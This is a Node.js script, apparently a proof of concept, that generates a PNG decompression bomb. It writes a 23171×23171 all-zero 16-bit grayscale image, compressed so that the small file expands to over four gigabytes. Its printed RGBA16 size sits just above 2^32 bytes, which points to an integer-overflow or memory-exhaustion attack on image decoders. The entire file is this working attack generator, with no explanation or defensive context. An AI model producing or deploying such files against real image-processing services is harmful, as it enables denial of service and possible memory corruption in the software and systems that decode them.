import fs from 'node:fs';
import path from 'node:path';
import { Readable, Writable } from 'node:stream';
import { pipeline } from 'node:stream/promises';
import { createDeflate, crc32 } from 'node:zlib';

const width = 23171;
const height = 23171;
const output = path.resolve(process.argv[2] ?? 'poc/generated.png');

function writeChunk(fd, type, payload) {
  const header = Buffer.alloc(8);
  header.writeUInt32BE(payload.length, 0);
  header.write(type, 4, 4, 'ascii');
  fs.writeSync(fd, header);
  fs.writeSync(fd, payload);
  const checksum = Buffer.alloc(4);
  checksum.writeUInt32BE(crc32(payload, crc32(Buffer.from(type, 'ascii'))));
  fs.writeSync(fd, checksum);
}

fs.mkdirSync(path.dirname(output), { recursive: true });
const fd = fs.openSync(output, 'w+');

try {
  fs.writeSync(fd, Buffer.from('89504e470d0a1a0a', 'hex'));

  const header = Buffer.alloc(13);
  header.writeUInt32BE(width, 0);
  header.writeUInt32BE(height, 4);
  header[8] = 16; // 16-bit samples
  header[9] = 0;  // grayscale
  writeChunk(fd, 'IHDR', header);

  const lengthOffset = fs.fstatSync(fd).size;
  fs.writeSync(fd, Buffer.from('0000000049444154', 'hex'));
  let compressedLength = 0;
  let checksum = crc32(Buffer.from('IDAT'));
  const row = Buffer.alloc(width * 2 + 1); // filter byte 0 + zero-valued pixels

  function* rows() {
    for (let index = 0; index < height; index += 1) yield row;
  }

  await pipeline(
    Readable.from(rows()),
    createDeflate({ level: 9 }),
    new Writable({
      write(chunk, encoding, callback) {
        try {
          fs.writeSync(fd, chunk);
          compressedLength += chunk.length;
          checksum = crc32(chunk, checksum);
          callback();
        } catch (error) {
          callback(error);
        }
      },
    }),
  );

  const idatChecksum = Buffer.alloc(4);
  idatChecksum.writeUInt32BE(checksum);
  fs.writeSync(fd, idatChecksum);
  writeChunk(fd, 'IEND', Buffer.alloc(0));

  const length = Buffer.alloc(4);
  length.writeUInt32BE(compressedLength);
  fs.writeSync(fd, length, 0, 4, lengthOffset);

  console.log(`${output}: ${fs.fstatSync(fd).size.toLocaleString()} bytes`);
  console.log(`RGBA16 output size: ${(width * height * 4 * 2).toLocaleString()} bytes`);
} finally {
  fs.closeSync(fd);
}
